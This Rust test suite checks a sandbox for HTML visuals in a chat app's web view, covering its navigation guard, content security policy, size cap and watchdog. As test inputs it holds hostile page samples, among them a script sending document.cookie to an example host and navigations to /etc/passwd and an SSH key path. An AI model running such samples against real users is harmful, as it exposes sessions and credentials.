//! What a hostile visual tries and what refuses it, as far as that can be said with no web view: a `fetch`, an image from the internet, a click on a link, `window.open`, a form that is posted, a page of five
//! megabytes and a page that never ends. The page that is handed over carries the policy that refuses a request for an address, a frame, a worker, a form and a base address; the guard of the host refuses
//! every navigation after the load of the page itself, and every window, chooser and download; and the watch cuts a page that stops answering. Each refusal has its words, and none of them can freeze the window:
//! the guard and the watch are plain decisions that are made when the system asks or a timer fires.

use super::html::*;
use crate::chat_ui::mermaid;
use std::time::{Duration, Instant};

fn colors() -> mermaid::Colors {
    mermaid::Colors {
        text: "#d4d4d4".into(),
        dim: "#9a9a9a".into(),
        line: "#707070".into(),
        fill: "#2a2a2a".into(),
        stroke: "#5a8fd8".into(),
        ground: "#1e1e1e".into(),
        frame: "#232a35".into(),
    }
}

/// A guard whose page was given: the only navigation that the host allows has happened.
fn after_the_load() -> Guard {
    let mut guard = Guard::default();
    assert_eq!(guard.decide(Ask::Navigate { url: "about:blank", nav: Nav::Other, main: true }), Verdict::Allow);
    assert!(guard.given());
    guard
}

fn goes(guard: &mut Guard, url: &str) -> Verdict {
    guard.decide(Ask::Navigate { url, nav: Nav::Other, main: true })
}

#[test]
fn the_load_of_the_page_itself_is_the_only_navigation_that_is_allowed_and_it_is_allowed_once() {
    for first in ["about:blank", "", "  about:blank  "] {
        let mut guard = Guard::default();
        assert!(!guard.given());
        assert_eq!(goes(&mut guard, first), Verdict::Allow, "{first:?}");
        assert!(guard.given());
        assert_eq!(goes(&mut guard, "about:blank"), Verdict::Refuse(Why::Network), "a second load of a blank address is the page asking");
        assert_eq!(goes(&mut guard, ""), Verdict::Refuse(Why::Network));
    }
    // What is not the load of the page is refused before it, and the page is still not given.
    let mut guard = Guard::default();
    assert_eq!(goes(&mut guard, "https://example.com/"), Verdict::Refuse(Why::Network));
    assert_eq!(guard.decide(Ask::Navigate { url: "about:blank", nav: Nav::Link, main: true }), Verdict::Refuse(Why::Link));
    assert_eq!(guard.decide(Ask::Navigate { url: "about:blank", nav: Nav::Form, main: true }), Verdict::Refuse(Why::Form));
    assert_eq!(guard.decide(Ask::Navigate { url: "about:blank", nav: Nav::Other, main: false }), Verdict::Refuse(Why::Network), "a frame of the page is not the page");
    assert!(!guard.given(), "none of them was the load");
    assert_eq!(goes(&mut guard, "about:blank"), Verdict::Allow, "and the load that is the page's own still is allowed");
}

#[test]
fn a_page_that_goes_to_the_internet_by_a_script_a_refresh_or_a_frame_is_refused_as_a_request_for_an_address() {
    let mut guard = after_the_load();
    for url in [
        "https://example.com/",
        "http://127.0.0.1:8790/v1",
        "HTTPS://EXAMPLE.COM/",
        " https://example.com/ ",
        "//example.com/",
        "ftp://example.com/file",
        "ws://example.com/socket",
        "wss://example.com/socket",
        "data:text/html,<p>hello</p>",
        "blob:null/0f1e2d3c",
        "about:srcdoc",
        "relative/path.html",
    ] {
        assert_eq!(goes(&mut guard, url), Verdict::Refuse(Why::Network), "{url:?}");
        assert_eq!(guard.decide(Ask::Navigate { url, nav: Nav::Other, main: false }), Verdict::Refuse(Why::Network), "{url:?} in a frame");
    }
}

#[test]
fn a_click_on_a_link_a_form_a_window_a_chooser_and_a_download_are_each_refused_by_name() {
    let mut guard = after_the_load();
    for url in ["https://example.com/", "mailto:someone@example.com", "file:///etc/passwd", "#section", "javascript:alert(1)"] {
        for main in [true, false] {
            assert_eq!(guard.decide(Ask::Navigate { url, nav: Nav::Link, main }), Verdict::Refuse(Why::Link), "a click on {url:?}");
            assert_eq!(guard.decide(Ask::Navigate { url, nav: Nav::Form, main }), Verdict::Refuse(Why::Form), "a form to {url:?}");
        }
        assert_eq!(guard.decide(Ask::Window { url }), Verdict::Refuse(Why::Window), "a window at {url:?}");
    }
    assert_eq!(guard.decide(Ask::Window { url: "" }), Verdict::Refuse(Why::Window), "window.open with no address is a window too");
    assert_eq!(guard.decide(Ask::Chooser), Verdict::Refuse(Why::File));
    assert_eq!(guard.decide(Ask::Download), Verdict::Refuse(Why::Download));
}

#[test]
fn a_page_that_goes_to_a_file_a_program_or_a_script_address_is_refused_as_what_it_asked_for() {
    let mut guard = after_the_load();
    for url in ["file:///etc/passwd", "FILE:///Users/someone/.ssh/id_ed25519", "file://localhost/tmp/x"] {
        assert_eq!(goes(&mut guard, url), Verdict::Refuse(Why::File), "{url:?}");
    }
    for url in ["mailto:someone@example.com", "tel:+15550100", "facetime://someone", "slack://open", "x-apple.systempreferences:com.apple.preference.security", "vscode://file/tmp/x"] {
        assert_eq!(goes(&mut guard, url), Verdict::Refuse(Why::Program), "{url:?}");
    }
    assert_eq!(goes(&mut guard, "javascript:alert(1)"), Verdict::Refuse(Why::Other));
    // Nothing that was refused changed what the guard allows: it still allows nothing.
    assert_eq!(goes(&mut guard, "about:blank"), Verdict::Refuse(Why::Network));
}

#[test]
fn every_refusal_is_said_in_words_and_counted_and_the_last_is_kept_for_the_tip() {
    let words = [
        (Why::Network, "a request for an address"),
        (Why::Link, "a click on a link"),
        (Why::Form, "a form that was sent"),
        (Why::Window, "a window of its own"),
        (Why::Download, "a download"),
        (Why::File, "a file"),
        (Why::Program, "a program"),
        (Why::Other, "something else"),
    ];
    let now = Instant::now();
    let mut live = Live::begin(now);
    for (count, (why, said)) in words.iter().enumerate() {
        assert_eq!(why.words(), *said);
        live.hear(Event::Refused(*why), now);
        assert_eq!((live.refused() as usize, live.last), (count + 1, Some(*why)));
    }
    assert_eq!(refused_line(live.refused()).as_deref(), Some("No network here: 8 requests refused"));
}

/// What the page hands over for a source that tries something: the page is made (the refusing is the policy's and the host's), and what it tried is after the policy and inside the body.
fn made_of(source: &str) -> String {
    let page = Page::of(source, &colors(), true).unwrap_or_else(|why| panic!("{source:?}: {why:?}"));
    let policy = page.document.find(POLICY).expect("the policy stands in the page");
    let tried = page.document.find(source).expect("what it tried stands in the page as it was written");
    assert!(policy < tried, "the policy comes first: {}", page.document);
    assert!(page.document[tried..].ends_with("</body></html>"), "what it wrote ends in the page's own end");
    page.document
}

#[test]
fn a_page_that_tries_the_network_a_link_a_window_or_a_form_is_still_the_page_with_the_policy_before_it() {
    for source in [
        "<script>fetch('https://example.com/steal?c='+document.cookie)</script>",
        "<script>new XMLHttpRequest().open('GET','http://127.0.0.1:8790/v1/models')</script>",
        "<img src=\"https://example.com/pixel.png\">",
        "<link rel=\"stylesheet\" href=\"https://example.com/x.css\"><script src=\"https://example.com/x.js\"></script>",
        "<a id=\"go\" href=\"https://example.com/\">go</a><script>go.click()</script>",
        "<script>window.open('https://example.com/')</script>",
        "<form id=\"f\" method=\"post\" action=\"https://example.com/\"><input name=\"a\"></form><script>f.submit()</script>",
        "<meta http-equiv=\"refresh\" content=\"0; url=https://example.com/\">",
        "<iframe src=\"https://example.com/\"></iframe><iframe srcdoc=\"<p>x</p>\"></iframe>",
        "<base href=\"https://example.com/\"><img src=\"pixel.png\">",
        "<script>new WebSocket('wss://example.com/')</script>",
        "<script>navigator.sendBeacon('https://example.com/', 'x')</script>",
        "<script>navigator.clipboard.writeText('x')</script>",
        "<script>location = 'file:///etc/passwd'</script>",
        "<script>location = 'mailto:someone@example.com'</script>",
        "</body></html><head><meta http-equiv=\"Content-Security-Policy\" content=\"default-src *\"></head><body>",
        "<!doctype html><html><head><title>mine</title></head><body>its own page</body></html>",
    ] {
        let document = made_of(source);
        assert_eq!(
            document.to_ascii_lowercase().matches("<!doctype").count(),
            1 + source.to_ascii_lowercase().matches("<!doctype").count(),
            "the page adds its own document and what it wrote is only text in it: {document}"
        );
    }
    // The policy that stands first refuses each of them: the directive for each kind of ask is `'none'`, and a later policy can only narrow it.
    for (ask, directive) in [
        ("fetch, XMLHttpRequest, WebSocket, a beacon", "connect-src 'none'"),
        ("a frame", "frame-src 'none'"),
        ("a worker", "worker-src 'none'"),
        ("a form that is posted", "form-action 'none'"),
        ("a base address", "base-uri 'none'"),
        ("an object or an embed", "object-src 'none'"),
        ("anything that nothing else names", "default-src 'none'"),
        ("a picture from an address", "img-src data:"),
    ] {
        assert!(POLICY.contains(directive), "{ask}: {POLICY}");
    }
    // It is read from a file and written into an attribute of the page: one line, with nothing after its last directive, and no quote that would end the attribute.
    assert!(!POLICY.contains('\n') && !POLICY.contains('"') && POLICY.ends_with("base-uri 'none'"), "{POLICY:?}");
}

#[test]
fn a_page_of_five_megabytes_is_cut_before_a_view_is_made_and_a_page_at_the_most_is_one_page() {
    let big = format!("<script>var x = \"{}\";</script>", "a".repeat(5 * 1024 * 1024));
    let began = Instant::now();
    assert_eq!(Page::of(&big, &colors(), true), Err(Unfit::TooBig(big.len())));
    assert!(began.elapsed() < crate::testkit::slack_for(Duration::from_secs(1)), "the refusal is a length and costs nothing: {:?}", began.elapsed());
    let most = format!("<p>{}</p>", "a".repeat(MOST_HTML - 7));
    assert_eq!(most.len(), MOST_HTML);
    assert!(Page::of(&most, &colors(), true).is_ok());
}

#[test]
fn a_page_that_never_ends_stops_answering_and_is_cut_whatever_it_was_doing_before() {
    // `while (true) {}` after two good beats: the page's thread is held and the watch script, which runs on it, says nothing more. The card is cut within the silence a page may have, and says so.
    let began = Instant::now();
    let mut live = Live::begin(began);
    let first = began + Duration::from_millis(300);
    let second = first + BEAT;
    assert_eq!(live.hear(Event::Beat { height: 120.0, refused: 0, last: None }, first), Change::Height);
    live.hear(Event::Beat { height: 120.0, refused: 0, last: None }, second);
    let mut tick = second;
    let mut cut_at = None;
    // The window looks at a page on the screen every second beat, as it does: the loop of a page that cannot be asked ends when the silence is as long as the most.
    for _ in 0..40 {
        tick += BEAT * 2;
        if live.check(tick) {
            cut_at = Some(tick - second);
            break;
        }
    }
    let cut_at = cut_at.expect("the page was cut");
    assert!(cut_at >= SILENT_FOR && cut_at <= SILENT_FOR + BEAT * 2, "cut after {cut_at:?}, which is the silence a page may have and one look of the window");
    assert_eq!(live.stopped(), Some(&Stop::Silent));
    // A page that is not on the screen is not asked: the window gives it its time again when it is shown, so a page that was scrolled away is not cut for being slowed down by the system.
    let mut away = Live::begin(began);
    away.hear(Event::Beat { height: 120.0, refused: 0, last: None }, first);
    away.shown_again(began + Duration::from_secs(300));
    assert!(!away.check(began + Duration::from_secs(300) + SILENT_FOR - Duration::from_millis(1)));
}

#[test]
fn the_page_cannot_see_how_it_is_watched_and_its_own_scripts_are_fenced_by_a_script_of_ours() {
    let page = Page::of("<p>hi</p>", &colors(), true).unwrap();
    // The two scripts are given to the view by the host, each in its own world, and are no part of the page's text.
    for script in [WATCH_SCRIPT, PAGE_SCRIPT] {
        assert!(!page.document.contains(script), "the page's document does not carry the script");
    }
    assert!(!page.document.contains("messageHandlers") && !page.document.contains("cursio"), "{}", page.document);
    // The page's own world is given no handler to talk to the window through: the watch script is the one that has it, and it sends only its own message.
    assert!(WATCH_SCRIPT.contains("webkit.messageHandlers.cursio.postMessage('b '+h+' '+count+' '+last)"));
    assert!(WATCH_SCRIPT.contains(&format!("messageHandlers.{HANDLER}.postMessage")), "the script talks to the handler that the host registers");
    assert!(!PAGE_SCRIPT.contains("messageHandlers") && !PAGE_SCRIPT.contains("postMessage"));
    // What is taken from the page's world is what it could reach outside by: a window of its own, a peer, the clipboard, a camera, a microphone and a worker of the system.
    for taken in ["'open'", "RTCPeerConnection", "clipboard", "mediaDevices", "geolocation", "serviceWorker", "Notification"] {
        assert!(PAGE_SCRIPT.contains(taken), "{taken}");
    }
    // The message of the watch script is what `from_page` reads, word for word: a count of the policy's refusals and the directive of the last.
    assert!(WATCH_SCRIPT.contains("securitypolicyviolation") && WATCH_SCRIPT.contains("violatedDirective"));
    assert_eq!(from_page("b 120 2 form-action"), Some(Event::Beat { height: 120.0, refused: 2, last: Some(Why::Form) }));
}

#[test]
fn a_window_that_a_script_asks_for_is_none_and_is_counted_as_a_refused_window() {
    // The stand-in for `window.open` tells the watch by the event that the policy's refusals are told by, with every member that the system's constructor asks of it (it throws without them).
    for word in ["violatedDirective:'window-open'", "disposition:'enforce'", "documentURI:", "blockedURI:", "effectiveDirective:", "originalPolicy:", "statusCode:"] {
        assert!(PAGE_SCRIPT.contains(word), "{word}");
    }
    assert!(PAGE_SCRIPT.contains("return null;"), "a window that was not made is nothing");
    assert!(!PAGE_SCRIPT.contains("postMessage"), "the page's world still has no handler to talk through");
    // What the watch makes of it: a count, and the last refusal named a window.
    assert_eq!(Why::of_directive("window-open"), Some(Why::Window));
    assert_eq!(from_page("b 90 2 window-open"), Some(Event::Beat { height: 90.0, refused: 2, last: Some(Why::Window) }));
}

/// The host is a file that no test can run (it needs a window of the system), so what keeps the wall up is read off its text: the network of every view is shut before the page is loaded,
/// a system that has neither switch makes no view, and a view that is let go of has its process ended where the view answers to the message that does it.
#[test]
fn the_host_shuts_the_network_of_each_view_before_it_loads_the_page_and_makes_none_where_it_cannot() {
    let host = crate::testkit::tree::read("src/chat_ui/visual/web_view.rs");
    let shut = host.find("Self::shut_network(&configuration)?").expect("make shuts the network of a view");
    let load = host.find("loadHTMLString").expect("make loads the page");
    assert!(shut < load, "the network is shut before the page is loaded");
    for message in ["_setLoadsFromNetwork:", "_setAllowedNetworkHosts:", "_killWebContentProcessAndResetState"] {
        assert!(host.contains(&format!("sel!({message})")), "the host sends {message}, where the class answers to it");
    }
    assert!(host.contains("if shut == 0 {\n            return Err("), "a system with neither switch makes no view");
    assert!(host.contains("if responds(&view.web, sel!(_killWebContentProcessAndResetState)) {"), "the process of a view that is let go of is ended, where the view answers to it");
}
